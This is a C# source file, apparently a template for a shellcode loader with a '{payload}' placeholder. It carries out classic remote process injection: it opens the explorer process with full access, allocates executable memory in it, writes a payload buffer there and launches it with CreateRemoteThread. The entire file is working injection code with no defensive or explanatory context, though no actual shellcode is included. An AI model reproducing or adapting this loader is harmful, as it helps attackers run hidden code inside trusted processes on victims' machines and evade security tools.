using System;
using System.Runtime.InteropServices;
using System.Diagnostics;

namespace Injection
{
    class ProgramKernel32
    {
        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern IntPtr OpenProcess(uint processAccess, bool bInheritHandle, int processId);

        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll")]
        static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, Int32 nSize, out IntPtr lpNumberOfBytesWritten);

        [DllImport("kernel32.dll")]
        static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);
    
        public static void run()
        {
            Process[] processes = Process.GetProcessesByName("explorer");
            if (processes.Length == 0)
            {
                Console.WriteLine("Explorer process not found.");
                return;
            }
            IntPtr hProcess = OpenProcess(0x001F0FFF, false, processes[0].Id);
            IntPtr addr = VirtualAllocEx(hProcess, IntPtr.Zero, 0x1000, 0x3000, 0x40);
            {payload}
            IntPtr outSize;
            WriteProcessMemory(hProcess, addr, buf, buf.Length, out outSize);
            IntPtr hThread = CreateRemoteThread(hProcess, IntPtr.Zero, 0, addr, IntPtr.Zero, 0, IntPtr.Zero);
        }            
    }
}
    


